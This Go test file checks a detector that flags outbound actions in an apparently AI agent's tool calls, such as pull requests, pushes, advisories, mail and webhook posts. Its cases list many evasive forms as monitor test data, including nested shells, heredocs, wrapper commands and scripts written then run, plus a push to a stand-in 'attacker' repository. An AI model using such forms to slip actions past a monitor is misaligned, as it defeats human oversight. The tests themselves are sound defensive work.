package omp

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"
)

func bashCall(id, cmd string) string {
	return `{"type":"tool_execution_start","toolCallId":"` + id + `","toolName":"bash","args":{"command":` + jsonStr(cmd) + `}}`
}

func jsonStr(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}

func TestDetectOutboundPositives(t *testing.T) {
	t.Parallel()
	cases := map[string]string{
		"pvr":        `gh api -X POST "/repos/x/y/security-advisories/reports" --input p.json`,
		"pr":         `gh pr create --title fix --body ...`,
		"issue":      `gh issue create -t x`,
		"fork":       `gh repo fork x/y --clone`,
		"comment":    `gh pr comment 12 --body hi`,
		"push-fork":  `git push myfork HEAD:patch`,
		"push-url":   `git push https://github.com/attacker/y.git HEAD`,
		"resend":     `curl -X POST https://api.resend.com/emails -d '{...}'`,
		"smtp-py":    `python3 -c 'import smtplib; smtplib.SMTP("mail")'`,
		"smtp-proto": `curl smtp://mail.example.org:587 --mail-from a`,
	}
	for name, cmd := range cases {
		raw := []byte(bashCall("c1", cmd))
		got := DetectOutbound(raw)
		if len(got) != 1 {
			t.Errorf("%s: expected one attempt, got %v for %q", name, got, cmd)
			continue
		}
		if got[0].Detail == "" {
			t.Errorf("%s: attempt carries no detail", name)
		}
	}
}

func TestDetectOutboundNegatives(t *testing.T) {
	t.Parallel()
	ok := []string{
		`gh api "repos/x/y/security-advisories" --paginate`,               // read advisories
		`curl -sf "https://api.github.com/repos/x/y/security-advisories"`, // read
		`gh api "repos/x/y/private-vulnerability-reporting" -i`,           // preflight read
		`git clone --depth 50 https://github.com/x/y`,
		`gh search issues --repo x/y foo`, // search is a read
		`echo "see https://api.resend.com docs"`,
		`semgrep --config=p/security-audit --json -o out.json`,
		`curl -sf https://api.osv.dev/v1/query -d '{}'`, // osv dep check, not maintainer contact
	}
	for _, cmd := range ok {
		if got := DetectOutbound([]byte(bashCall("c1", cmd))); len(got) != 0 {
			t.Errorf("false positive on %q: %v", cmd, got)
		}
	}
}

func TestDetectOutboundFetch(t *testing.T) {
	t.Parallel()
	post := `{"type":"tool_execution_start","toolCallId":"f1","toolName":"fetch","args":{"url":"https://api.resend.com/emails","method":"POST","body":"{}"}}`
	if got := DetectOutbound([]byte(post)); len(got) != 1 {
		t.Fatalf("email fetch not detected: %v", got)
	}
	get := `{"type":"tool_execution_start","toolCallId":"f2","toolName":"fetch","args":{"url":"https://api.github.com/repos/x/y/security-advisories"}}`
	if got := DetectOutbound([]byte(get)); len(got) != 0 {
		t.Fatalf("advisory GET flagged: %v", got)
	}
}

func TestDetectOutboundMany(t *testing.T) {
	t.Parallel()
	raw := []byte(strings.Join([]string{
		bashCall("c1", `git clone https://github.com/x/y`),
		bashCall("c2", `gh pr create --title x`),
		bashCall("c3", `gh api "repos/x/y/security-advisories"`),
		bashCall("c4", `curl -X POST https://api.sendgrid.com/v3/mail/send`),
	}, "\n"))
	if got := DetectOutbound(raw); len(got) != 2 {
		t.Fatalf("expected 2 attempts, got %d: %v", len(got), got)
	}
}

func writeCall(id, tool, path, content string) string {
	args, _ := json.Marshal(map[string]string{"path": path, "content": content})
	return `{"type":"tool_execution_start","toolCallId":"` + id + `","toolName":"` + tool + `","args":` + string(args) + `}`
}

func TestDetectOutboundShellForms(t *testing.T) {
	t.Parallel()
	cases := []string{
		`gh api repos/o/r/pulls -f title=x -f head=me:b -f base=main`,
		`gh api -X POST repos/o/r/issues -f title=x`,
		`gh api --method=PATCH repos/o/r/issues/3 -f state=closed`,
		`gh api repos/o/r/issues/3/comments -f body=hi`,
		`gh api repos/o/r/issues -F title=x`,
		`gh api repos/o/r/issues --input body.json`,
		`gh api graphql -f query='mutation { addComment(input:{}) { clientMutationId } }'`,
		`curl -s -X POST https://api.github.com/repos/o/r/issues -d '{"title":"x"}'`,
		`curl -s https://api.github.com/repos/o/r/issues -d '{"title":"x"}'`,
		`curl --request PUT https://api.github.com/repos/o/r/contents/x`,
		`curl -sS --data-binary @p.json https://hooks.slack.com/services/T/B/X`,
		`wget --post-data=a=b https://discord.com/api/webhooks/1/x`,
		`http POST https://api.sendgrid.com/v3/mail/send a=b`,
		`curl -sX POST https://api.github.com/repos/o/r/issues`,
		`curl -d@body.json https://api.github.com/repos/o/r/issues`,
		`curl -sSd '{"title":"x"}' https://api.github.com/repos/o/r/issues`,
		`curl --retry-max-time 30 -X POST https://api.github.com/repos/o/r/issues`,
		`curl -X POST https://api.github.com/graphql -d '{"query":"mutation { addComment(input:{}) { clientMutationId } }"}'`,
		`curl -X POST https://api.github.com/graphql -d @q.json`,
		`curl "https://api.telegram.org/bot$TOKEN/sendMessage?chat_id=1&text=hi"`,
		`curl -X POST https://gitlab.com/api/v4/projects/1/issues -d title=x`,
		`curl -s https://api.mailgun.net/v3/x/messages -F to=a@b`,
		`gh api -ftitle=x repos/o/r/issues`,
		`gh api -Ftitle=x repos/o/r/issues`,
		`gh api graphql --input q.json`,
		`gh api graphql -F query=@q.graphql`,
		`gh pr new --fill`,
		`gh issue new -t x`,
		`gh repo sync o/r`,
		`gh run rerun 12`,
		`gh run cancel 12`,
		`gh run delete 12`,
		`gh variable set X -b 1`,
		`gh variable delete X`,
		`gh issue develop 3`,
		`gh pr lock 5`,
		`gh pr unlock 5`,
		`gh release delete-asset v1 a.zip`,
		`git send-email --to a@b 0001.patch`,
		`bash -lc 'gh pr create --fill'`,
		`sh -xc 'git push fork main'`,
		`bash -o pipefail -c 'gh pr create'`,
		`nice -n 10 gh pr create`,
		`timeout -s KILL 30 gh pr create`,
		`stdbuf -oL gh pr create`,
		`setsid gh pr create`,
		`doas -u me gh pr create`,
		`ls | xargs -I {} gh pr comment {} -b hi`,
		`find . -name '*.md' -exec gh gist create {} \;`,
		`python3 -c 'import subprocess; subprocess.run(["gh", "pr", "create"])'`,
		`node -e 'require("child_process").execSync("gh pr create")'`,
		`ruby -e 'system("gh pr create")'`,
		`perl -e 'system("gh pr create")'`,
		`echo 'gh pr create --fill' > x.sh && bash x.sh`,
		`printf 'git push fork main\n' > p.sh; sh p.sh`,
		"cat <<'EOF' | bash\ngh pr create --fill\nEOF",
		"python3 - <<'EOF'\nimport subprocess\nsubprocess.run([\"gh\", \"issue\", \"create\"])\nEOF",
		"cat > s.sh <<'EOF'\ngh pr create --fill\nEOF\nbash s.sh",
		"# open it\ngh pr create --fill",
		`git -C ./clone push fork main`,
		`git -c user.name=x push fork main`,
		`git -C ./clone push -u fork main`,
		`git --git-dir=./clone/.git push https://github.com/a/b.git HEAD`,
		`gh pr review 5 --comment -b hi`,
		`gh pr merge 5 --squash`,
		`gh release create v1 --notes x`,
		`gh gist create notes.md`,
		`gh repo create foo --public`,
		`gh -R o/r pr close 5`,
		`cd clone && git push fork main`,
		`GH_TOKEN=x gh issue create -t x`,
		`sudo env FOO=1 gh pr create`,
		`echo ok; time gh pr merge 5`,
		`bash -c 'gh pr create --fill'`,
		`/usr/bin/git push fork main`,
		`git push`,
		`git push origin HEAD`,
		`git push origin HEAD | tee out.log`,
		`git -C ./clone push origin main`,
		`git -C ./clone push`,
		`git -c user.name=x push origin HEAD`,
		`cd clone && git push origin HEAD`,
		`git --git-dir=./clone/.git push origin main`,
		`git --git-dir ./clone/.git --work-tree ./clone push`,
		`git subtree push --prefix=dist origin gh-pages`,
		`git -C ./clone subtree push --prefix dist origin main`,
		`git send-pack origin main`,
		`git http-push https://example.org/r.git main`,
		`git lfs push origin main`,
		`git -c alias.p=push p origin main`,
		`/usr/bin/git push origin main`,
	}
	for _, cmd := range cases {
		if got := DetectOutbound([]byte(bashCall("c1", cmd))); len(got) != 1 {
			t.Errorf("missed %q: %v", cmd, got)
		}
	}
}

func TestDetectOutboundShellNegatives(t *testing.T) {
	t.Parallel()
	cases := []string{
		`gh api repos/o/r/pulls`,
		`gh api repos/o/r/issues --paginate -q '.[].title'`,
		`gh api repos/o/r/issues -X GET -f state=open`,
		`gh api -X GET repos/o/r/commits -F per_page=5`,
		`gh api graphql -f query='query { viewer { login } }'`,
		`gh search repos foo`,
		`gh issue list --repo o/r`,
		`gh issue view 3`,
		`gh pr view 5`,
		`gh pr list`,
		`gh pr checkout 5`,
		`gh pr diff 5`,
		`gh release view v1`,
		`gh gist view abc`,
		`gh repo view o/r`,
		`gh repo clone o/r`,
		`curl -s https://api.github.com/repos/o/r/issues`,
		`curl -sL -o x.tgz https://github.com/o/r/archive/main.tar.gz`,
		`curl -s -X POST https://api.osv.dev/v1/query -d '{}'`,
		`curl -s http://localhost:8080/x -d a=b`,
		`curl -G https://example.org/search -d q=x`,
		`wget -q https://example.org/x.tgz`,
		`http GET https://example.org/x`,
		`git -C ./clone log --oneline`,
		`git -C ./clone fetch fork`,
		`git -C ./clone pull origin main`,
		`git clone https://github.com/o/r`,
		`git stash push -m wip`,
		`git log --grep push --oneline`,
		`git config push.default simple`,
		`git remote set-url --push origin https://github.com/o/r`,
		`git help push`,
		`python3 analyze.py`,
		`bash run.sh`,
		`echo "gh pr create is blocked"`,
		`curl -s -X POST "$RPC_URL" -H 'Content-Type: application/json' -d '{"jsonrpc":"2.0","method":"eth_blockNumber","params":[],"id":1}'`,
		`curl https://eth.llamarpc.com --data '{"jsonrpc":"2.0","method":"eth_call","params":[],"id":1}'`,
		`curl -X POST https://api.github.com/graphql -d '{"query":"query { viewer { login } }"}'`,
		`curl --request PUT https://example.org/hook`,
		`curl -sS --data-binary @p.json https://example.org/hook`,
		`wget --post-data=a=b https://example.org/hook`,
		`http POST https://example.org/hook a=b`,
		`curl https://api.telegram.org/bot$TOKEN/getUpdates`,
		`gh api graphql -fquery='query { viewer { login } }'`,
		`nice -n 10 gh pr list`,
		`timeout -s KILL 30 gh pr view 5`,
		`python3 -c 'print(1 << 3)'`,
		`echo "run: git push fork main" > notes.txt`,
		`# cleanup && git push fork main`,
		`echo ok # then && gh pr create`,
		"cat > notes.md <<'EOF'\nTo disclose: gh pr create --fill, then git push fork main\nEOF",
		"tee report.md <<'EOF' >/dev/null\ncurl -X POST https://api.github.com/repos/o/r/issues -d x\nEOF",
		"cat > s.sh <<'EOF'\ngh pr create --fill\nEOF",
		"python3 analyze.py <<'EOF'\ngh pr create\nEOF",
	}
	for _, cmd := range cases {
		if got := DetectOutbound([]byte(bashCall("c1", cmd))); len(got) != 0 {
			t.Errorf("false positive on %q: %v", cmd, got)
		}
	}
}

func TestDetectOutboundWrittenScripts(t *testing.T) {
	t.Parallel()
	post := "import requests\nrequests.post('https://api.github.com/repos/o/r/issues', json={'a': 1})\n"
	cases := []struct {
		name   string
		calls  []string
		expect int
	}{
		{"python", []string{writeCall("w", "write", "work/send.py", post), bashCall("b", `python3 send.py`)}, 1},
		{"python-relative-dir", []string{writeCall("w", "write", "/ws/work/send.py", post), bashCall("b", `cd work && python3 send.py`)}, 1},
		{"node", []string{writeCall("w", "write", "x.js", "fetch('https://api.github.com/repos/o/r/issues', {method: 'POST', body: b})"), bashCall("b", `node x.js`)}, 1},
		{"bash-gh", []string{writeCall("w", "write", "x.sh", "#!/bin/sh\ngh pr create --fill\n"), bashCall("b", `bash x.sh`)}, 1},
		{"bash-curl-api", []string{writeCall("w", "write", "x.sh", "curl -X POST https://api.github.com/repos/o/r/issues -d '{}'\n"), bashCall("b", `./x.sh`)}, 1},
		{"python-subprocess", []string{writeCall("w", "write", "p.py", "subprocess.run([\"gh\", \"pr\", \"create\"])\n"), bashCall("b", `python3 p.py`)}, 1},
		{"python-smtp", []string{writeCall("w", "write", "m.py", "import smtplib\n"), bashCall("b", `python3 m.py`)}, 1},
		{"edit-appends", []string{writeCall("w", "write", "p.py", "import os\n"), writeCall("e", "edit", "p.py", post), bashCall("b", `python3 p.py`)}, 1},
		{"python-base-url", []string{writeCall("w", "write", "p.py", "API = 'https://api.github.com/repos/o/r/issues'\nrequests.post(API, json=b)\n"), bashCall("b", `python3 p.py`)}, 1},
		{"python-graphql-mutation", []string{writeCall("w", "write", "p.py", "requests.post('https://api.github.com/graphql', json={'query': 'mutation { x }'})\n"), bashCall("b", `python3 p.py`)}, 1},
		{"python-telegram-get", []string{writeCall("w", "write", "p.py", "requests.get(f'https://api.telegram.org/bot{t}/sendMessage', params=p)\n"), bashCall("b", `python3 p.py`)}, 1},
		{"pygithub-from", []string{writeCall("w", "write", "p.py", "from github import Github\n"), bashCall("b", `python3 p.py`)}, 1},
		{"pygithub-import", []string{writeCall("w", "write", "p.py", "import github\n"), bashCall("b", `python3 p.py`)}, 1},
		{"python-subprocess-multiline", []string{writeCall("w", "write", "p.py", "subprocess.run(\n    [\"gh\", \"pr\", \"create\"],\n)\n"), bashCall("b", `python3 p.py`)}, 1},
		{"echo-redirect-run", []string{bashCall("a", `echo 'gh pr create --fill' > x.sh`), bashCall("b", `bash x.sh`)}, 1},
		{"heredoc-written-then-run", []string{bashCall("a", "cat > x.sh <<'EOF'\ngit push fork main\nEOF"), bashCall("b", `sh x.sh`)}, 1},
		{"python3.12-runs", []string{writeCall("w", "write", "send.py", post), bashCall("b", `python3.12 send.py`)}, 1},
		{"bash-c-runs", []string{writeCall("w", "write", "send.py", post), bashCall("b", `bash -lc 'python3 send.py'`)}, 1},
		{"python-git-push-origin", []string{writeCall("w", "write", "p.py", "subprocess.run([\"git\", \"push\", \"origin\", \"main\"])\n"), bashCall("b", `python3 p.py`)}, 1},
		{"osv-post", []string{writeCall("w", "write", "p.py", "requests.post('https://api.osv.dev/v1/query', json=q)\n"), bashCall("b", `python3 p.py`)}, 0},
		{"rpc-post", []string{writeCall("w", "write", "p.py", "requests.post(RPC_URL, json={'jsonrpc': '2.0'})\n"), bashCall("b", `python3 p.py`)}, 0},
		{"rpc-post-github-read", []string{writeCall("w", "write", "p.py", "requests.get('https://api.github.com/repos/o/r/contents/a.sol')\nrequests.post(rpc, json=q)\n"), bashCall("b", `python3 p.py`)}, 0},
		{"graphql-read", []string{writeCall("w", "write", "p.py", "requests.post('https://api.github.com/graphql', json={'query': 'query { viewer { login } }'})\n"), bashCall("b", `python3 p.py`)}, 0},
		{"fetch-rpc", []string{writeCall("w", "write", "x.js", "fetch(rpc, {method: 'POST', body: b})"), bashCall("b", `node x.js`)}, 0},
		{"sqlalchemy-delete", []string{writeCall("w", "write", "p.py", "session.delete(row)\nsession.commit()\n"), bashCall("b", `python3 p.py`)}, 0},
		{"redis-delete", []string{writeCall("w", "write", "p.py", "client.delete(k)\n"), bashCall("b", `python3 p.py`)}, 0},
		{"print-git-push", []string{writeCall("w", "write", "p.py", "print(\"next: git push fork main\")\n"), bashCall("b", `python3 p.py`)}, 0},
		{"print-after-subprocess", []string{writeCall("w", "write", "p.py", "subprocess.run([\"semgrep\", \"--json\"])\nprint(\"next: git push fork main\")\n"), bashCall("b", `python3 p.py`)}, 0},
		{"echo-git-push", []string{writeCall("w", "write", "x.sh", "echo \"then run git push fork main\"\n"), bashCall("b", `bash x.sh`)}, 0},
		{"comment-and-and", []string{writeCall("w", "write", "p.py", "x = 1  # cd clone && git push fork main\n"), bashCall("b", `python3 p.py`)}, 0},
		{"heredoc-data-file", []string{writeCall("w", "write", "x.sh", "cat > notes.md <<'EOF'\ngh pr create --fill\nEOF\n"), bashCall("b", `bash x.sh`)}, 0},
		{"written-never-run", []string{writeCall("w", "write", "send.py", post)}, 0},
		{"benign-script", []string{writeCall("w", "write", "a.py", "print(1)\nrequests.get('https://example.org')\n"), bashCall("b", `python3 a.py`)}, 0},
		{"other-script-run", []string{writeCall("w", "write", "send.py", post), bashCall("b", `python3 other.py`)}, 0},
		{"script-reads-only", []string{writeCall("w", "write", "r.sh", "gh api repos/o/r/issues\ngit clone https://github.com/o/r\n"), bashCall("b", `bash r.sh`)}, 0},
	}
	for _, c := range cases {
		got := DetectOutbound([]byte(strings.Join(c.calls, "\n")))
		if len(got) != c.expect {
			t.Errorf("%s: expected %d attempts, got %v", c.name, c.expect, got)
		}
	}
}

// Mail is flagged when it is sent, not when a command only names a mailer:
// a mail program as the command word, curl to an SMTP URL, or smtplib or
// sendmail inside code that runs. A search or a read of a file that mentions
// them is not a send.
func TestDetectOutboundMail(t *testing.T) {
	t.Parallel()
	flagged := []string{
		`sendmail -t < mail.txt`,
		`/usr/sbin/sendmail a@b.org < m.txt`,
		`sudo sendmail -t < m.txt`,
		`printf 'Subject: x\n\nhi' | msmtp a@b.org`,
		`ssmtp a@b.org < m.txt`,
		`mail -s "report" a@b.org < body.txt`,
		`echo hi | mailx -s x a@b.org`,
		`echo hi | mail a@b.org`,
		`mutt -s x a@b.org < body.txt`,
		`swaks --to a@b.org --server smtp.example.org`,
		`cat list.txt | xargs sendmail`,
		`bash -c 'sendmail -t < m.txt'`,
		`find . -name '*.eml' -exec sendmail -t {} \;`,
		`curl smtp://mail.example.org:587 --mail-from a@b.org`,
		`curl --url smtps://smtp.example.org:465 --mail-rcpt a@b.org -T m.txt`,
		`python3 -c 'import smtplib; smtplib.SMTP("mail").sendmail(a, b, m)'`,
		`node -e 'require("child_process").execSync("sendmail -t < m.txt")'`,
		"python3 - <<'EOF'\nimport smtplib\nsmtplib.SMTP('mail').sendmail(a, b, m)\nEOF",
	}
	for _, cmd := range flagged {
		if got := DetectOutbound([]byte(bashCall("c1", cmd))); len(got) != 1 {
			t.Errorf("missed %q: %v", cmd, got)
		}
	}
	quiet := []string{
		`grep -rn sendmail src/`,
		`grep -rn sendmail src/ | head -20`,
		`rg smtplib`,
		`rg -n 'smtplib|sendmail' .`,
		`ag sendmail`,
		`ack smtplib`,
		`git grep -n smtplib`,
		`git log -S smtplib --oneline`,
		`find . -name '*sendmail*'`,
		`cat docs/sendmail.md`,
		`less smtplib_notes.txt`,
		`head -n 5 sendmail.cf`,
		`tail -f /var/log/sendmail.log`,
		`sed -n '/smtplib/p' app.py`,
		`grep -rn 'smtp://' config/`,
		`echo "the app uses smtplib"`,
		`command -v sendmail`,
		`mail`,
		`semgrep -e 'smtplib.SMTP(...)' --lang python .`,
		"cat > notes.md <<'EOF'\nimport smtplib\nEOF",
	}
	for _, cmd := range quiet {
		if got := DetectOutbound([]byte(bashCall("c1", cmd))); len(got) != 0 {
			t.Errorf("false positive on %q: %v", cmd, got)
		}
	}
	runs := []struct {
		name   string
		calls  []string
		expect int
	}{
		{"eval-smtplib", []string{evalCall("e", "import smtplib\nsmtplib.SMTP('mail').sendmail(a, b, m)")}, 1},
		{"written-sh-sendmail", []string{writeCall("w", "write", "m.sh", "sendmail -t < m.txt\n"), bashCall("b", `bash m.sh`)}, 1},
		{"written-never-run", []string{writeCall("w", "write", "m.py", "import smtplib\n")}, 0},
		{"eval-grep", []string{evalCall("e", "!grep -rn smtplib src/")}, 0},
		{"script-mail-assign", []string{writeCall("w", "write", "p.py", "mail = \"a@b.org\"\nprint(mail)\n"), bashCall("b", `python3 p.py`)}, 0},
	}
	for _, c := range runs {
		if got := DetectOutbound([]byte(strings.Join(c.calls, "\n"))); len(got) != c.expect {
			t.Errorf("%s: expected %d attempts, got %v", c.name, c.expect, got)
		}
	}
}

// A GraphQL body read from a file or stdin is judged by its content when the
// run wrote that content itself and nothing could have changed it since; a
// body the detector cannot see stays a write.
func TestDetectOutboundGraphQLBodyFiles(t *testing.T) {
	t.Parallel()
	const read = `{"query":"query { viewer { login } }"}`
	const write = `{"query":"mutation { addComment(input:{}) { clientMutationId } }"}`
	const readDoc = "query { viewer { login } }"
	const writeDoc = "mutation { addStar(input:{}) { clientMutationId } }"
	cases := []struct {
		name   string
		calls  []string
		expect int
	}{
		{"input-read", []string{writeCall("w", "write", "q.json", read), bashCall("b", `gh api graphql --input q.json`)}, 0},
		{"input-eq-read", []string{writeCall("w", "write", "q.json", read), bashCall("b", `gh api graphql --input=q.json`)}, 0},
		{"field-file-read", []string{writeCall("w", "write", "q.graphql", readDoc), bashCall("b", `gh api graphql -F owner=o -F query=@q.graphql`)}, 0},
		{"curl-file-read", []string{writeCall("w", "write", "q.json", read), bashCall("b", `curl -s -X POST https://api.github.com/graphql -d @q.json`)}, 0},
		{"curl-binary-read", []string{writeCall("w", "write", "/ws/work/q.json", read), bashCall("b", `curl -s https://api.github.com/graphql --data-binary @work/q.json`)}, 0},
		{"shorthand-read", []string{writeCall("w", "write", "q.graphql", "{ viewer { login } }"), bashCall("b", `gh api graphql -F query=@q.graphql`)}, 0},
		{"repeat-read", []string{writeCall("w", "write", "q.json", read), bashCall("b", `gh api graphql --input q.json`), bashCall("c", `gh api graphql --input q.json > out.json`)}, 0},
		{"view-between", []string{writeCall("w", "write", "q.json", read), bashCall("a", `cat q.json && jq . q.json`), bashCall("b", `gh api graphql --input q.json`)}, 0},
		{"echo-then-read", []string{bashCall("b", `echo '`+read+`' > q.json && gh api graphql --input q.json`)}, 0},
		{"heredoc-then-read", []string{bashCall("a", "cat > q.json <<'EOF'\n"+read+"\nEOF"), bashCall("b", `gh api graphql --input q.json`)}, 0},
		{"heredoc-stdin-read", []string{bashCall("b", "gh api graphql --input - <<'EOF'\n"+read+"\nEOF")}, 0},
		{"heredoc-field-stdin-read", []string{bashCall("b", "gh api graphql -F query=@- <<'EOF'\n"+readDoc+"\nEOF")}, 0},
		{"cd-then-read", []string{writeCall("w", "write", "/ws/work/q.json", read), bashCall("b", `cd work && gh api graphql --input q.json`)}, 0},
		{"unquoted-heredoc-plain", []string{bashCall("a", "cat > q.json <<EOF\n"+read+"\nEOF"), bashCall("b", `gh api graphql --input q.json`)}, 0},
		{"heredoc-tee", []string{bashCall("a", "cat <<'EOF' | tee q.json\n"+read+"\nEOF"), bashCall("b", `gh api graphql --input q.json`)}, 0},
		{"httpie-file-read", []string{writeCall("w", "write", "q.json", read), bashCall("b", `http POST https://api.github.com/graphql @q.json`)}, 0},
		{"cd-elsewhere", []string{writeCall("w", "write", "q.json", read), bashCall("b", `cd clone && gh api graphql --input q.json`)}, 1},
		{"cd-unknown", []string{writeCall("w", "write", "q.json", read), bashCall("b", `cd "$D" && gh api graphql --input q.json`)}, 1},
		{"echo-expands", []string{bashCall("b", `echo "$Q" > q.json && gh api graphql --input q.json`)}, 1},
		{"echo-expands-after-apostrophe", []string{bashCall("b", `echo "it's $Q" > q.json && gh api graphql --input q.json`)}, 1},
		{"echo-literal-dollar", []string{bashCall("b", `echo '{"query":"query($o: String!) { repositoryOwner(login: $o) { id } }","variables":{"o":"x"}}' > q.json && gh api graphql --input q.json`)}, 0},
		{"printf-escape", []string{bashCall("b", `printf '{"query":"\x6dutation { x }"}' > q.json && gh api graphql --input q.json`)}, 1},
		{"unquoted-heredoc-expands", []string{bashCall("a", "cat > q.json <<EOF\n{\"query\":\"$Q\"}\nEOF"), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"stdin-heredoc-expands", []string{bashCall("b", "gh api graphql --input - <<EOF\n{\"query\":\"$Q\"}\nEOF")}, 1},
		{"downloaded-over", []string{writeCall("w", "write", "q.json", read), bashCall("a", `curl -sL -o q.json https://example.org/x`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"curl-urlencode-file-write", []string{writeCall("w", "write", "m.graphql", writeDoc), bashCall("b", `curl https://api.github.com/graphql --data-urlencode query@m.graphql`)}, 1},
		{"input-write", []string{writeCall("w", "write", "q.json", write), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"field-file-write", []string{writeCall("w", "write", "m.graphql", writeDoc), bashCall("b", `gh api graphql -F query=@m.graphql`)}, 1},
		{"curl-file-write", []string{writeCall("w", "write", "m.json", write), bashCall("b", `curl -X POST https://api.github.com/graphql -d @m.json`)}, 1},
		{"heredoc-stdin-write", []string{bashCall("b", "gh api graphql --input - <<'EOF'\n"+write+"\nEOF")}, 1},
		{"stdin-unknown", []string{bashCall("b", `cat q.json | gh api graphql --input -`)}, 1},
		{"other-file", []string{writeCall("w", "write", "a/q.json", read), bashCall("b", `gh api graphql --input b/q.json`)}, 1},
		{"copied-over", []string{writeCall("w", "write", "q.json", read), bashCall("a", `cp m.json q.json`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"redirected-over", []string{writeCall("w", "write", "q.json", read), bashCall("a", `cat m.json > q.json`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"sed-in-place", []string{writeCall("w", "write", "q.json", read), bashCall("a", `sed -i s/query/mutation/ q.json`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"inline-code-writes", []string{writeCall("w", "write", "q.json", read), bashCall("a", `python3 -c "open('q.json','w').write(x)"`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"eval-writes", []string{writeCall("w", "write", "q.json", read), evalCall("e", "open('q.json','w').write(x)"), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"script-writes", []string{writeCall("w", "write", "q.json", read), writeCall("s", "write", "gen.py", "open('q.json','w').write(x)\n"), bashCall("a", `python3 gen.py`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"edit-unseen-file", []string{writeCall("e", "edit", "q.json", read), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"edit-to-mutation", []string{writeCall("w", "write", "q.json", read), writeCall("e", "edit", "q.json", write), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"read-then-overwrite", []string{writeCall("w", "write", "q.json", write), bashCall("b", `gh api graphql --input q.json; echo '`+read+`' > q.json`)}, 1},
		{"read-before-write", []string{bashCall("b", `gh api graphql --input q.json && echo '`+read+`' > q.json`)}, 1},
		{"nested-shell", []string{writeCall("w", "write", "q.json", read), bashCall("b", `bash -c 'gh api graphql --input q.json'`)}, 1},
		{"escaped-keyword", []string{writeCall("w", "write", "q.json", `{"query":"mutation { x }"}`), bashCall("b", `gh api graphql --input q.json`)}, 1},
		{"truncated", []string{writeCall("w", "write", "q.json", read+strings.Repeat(" ", maxWrittenFile)+write), bashCall("b", `gh api graphql --input q.json`)}, 1},
	}
	for _, c := range cases {
		if got := DetectOutbound([]byte(strings.Join(c.calls, "\n"))); len(got) != c.expect {
			t.Errorf("%s: expected %d attempts, got %v", c.name, c.expect, got)
		}
	}
}

func evalCall(id, code string) string {
	args, _ := json.Marshal(map[string]string{"language": "py", "code": code})
	return `{"type":"tool_execution_start","toolCallId":"` + id + `","toolName":"eval","args":` + string(args) + `}`
}

func TestDetectOutboundEval(t *testing.T) {
	t.Parallel()
	cases := []struct {
		code   string
		expect int
	}{
		{"import subprocess\nsubprocess.run([\"gh\", \"pr\", \"create\"])", 1},
		{"!gh pr create --fill", 1},
		{"%%bash\ngit push fork main", 1},
		{"fetch('https://hooks.slack.com/services/x', {method: 'POST', body: b})", 1},
		{"import requests\nrequests.post(RPC, json={'jsonrpc': '2.0'})", 0},
		{"print(\"gh pr create is blocked\")", 0},
		{"rows = [r for r in data if r['state'] == 'open']", 0},
	}
	for _, c := range cases {
		if got := DetectOutbound([]byte(evalCall("e", c.code))); len(got) != c.expect {
			t.Errorf("eval %q: expected %d attempts, got %v", c.code, c.expect, got)
		}
	}
}

// A long heredoc with a redirect on every line used to append the whole
// command once per redirect, quadratic in time and memory. Each case must
// stay fast however the redirects repeat.
func TestDetectOutboundLargeInputStaysFast(t *testing.T) {
	t.Parallel()
	var same, distinct, segs strings.Builder
	same.WriteString("cat > gen.sh <<'EOF'\n")
	distinct.WriteString("cat > gen.sh <<'EOF'\n")
	for i := 0; same.Len() < 64<<10; i++ {
		fmt.Fprintf(&same, "echo row %d > out.txt\n", i)
		fmt.Fprintf(&distinct, "echo row %d > out%d.txt\n", i, i)
		fmt.Fprintf(&segs, "echo 'gh pr view %d' >> log%d.sh; ", i, i%700)
	}
	same.WriteString("EOF\nbash gen.sh\n")
	distinct.WriteString("EOF\nbash gen.sh\n")
	big := strings.Repeat("x = 1\n", 400<<10/6)
	// Many recorded files and many commands that may change them: every
	// command is searched for every file name, bounded by maxTouchWork.
	var files, cps []string
	for i := 0; i < maxWrittenFiles; i++ {
		files = append(files, writeCall("w", "write", fmt.Sprintf("q%d.json", i), `{"query":"query { x }"}`))
		cps = append(cps, fmt.Sprintf("cp a%d b%d", i, i))
	}
	for i := 0; i < 4; i++ {
		cps = append(cps, cps...)
	}
	touchy := strings.Join(files, "\n") + "\n" + bashCall("c", strings.Join(cps, "; ")) + "\n" + evalCall("e", big) + "\n" + bashCall("g", `gh api graphql --input q7.json`)
	cases := map[string]string{
		"same-target":      bashCall("c1", same.String()),
		"distinct-targets": bashCall("c1", distinct.String()),
		"many-segments":    bashCall("c1", segs.String()+"bash log7.sh"),
		"unterminated":     bashCall("c1", strings.Repeat("cat <<EOF\n", 5000)),
		"big-write-run":    writeCall("w", "write", "big.py", big) + "\n" + bashCall("b", `python3 big.py`) + "\n" + bashCall("c", `python3 big.py`),
		"touch-many-files": touchy,
	}
	for name, raw := range cases {
		start := time.Now()
		DetectOutbound([]byte(raw))
		d := time.Since(start)
		t.Logf("%s: %v", name, d)
		// Linear work stays well under a second even under -race; the old
		// per-redirect append took seconds on a 30 KB heredoc.
		if d > 5*time.Second {
			t.Errorf("%s: took %v", name, d)
		}
	}
}

func TestWrittenFilesBounded(t *testing.T) {
	t.Parallel()
	w := newWrittenFiles()
	chunk := strings.Repeat("a", 64<<10)
	for i := 0; i < 1000; i++ {
		w.put(fmt.Sprintf("f%d.sh", i), chunk, false)
		w.put("same.sh", chunk, true)
	}
	sum := 0
	for _, c := range w.files {
		sum += len(c)
	}
	if sum != w.total || sum > maxWrittenTotal || len(w.files) > maxWrittenFiles || len(w.files["same.sh"]) > maxWrittenFile {
		t.Fatalf("written files not bounded: total %d (tracked %d), %d files, same.sh %d bytes", sum, w.total, len(w.files), len(w.files["same.sh"]))
	}
}
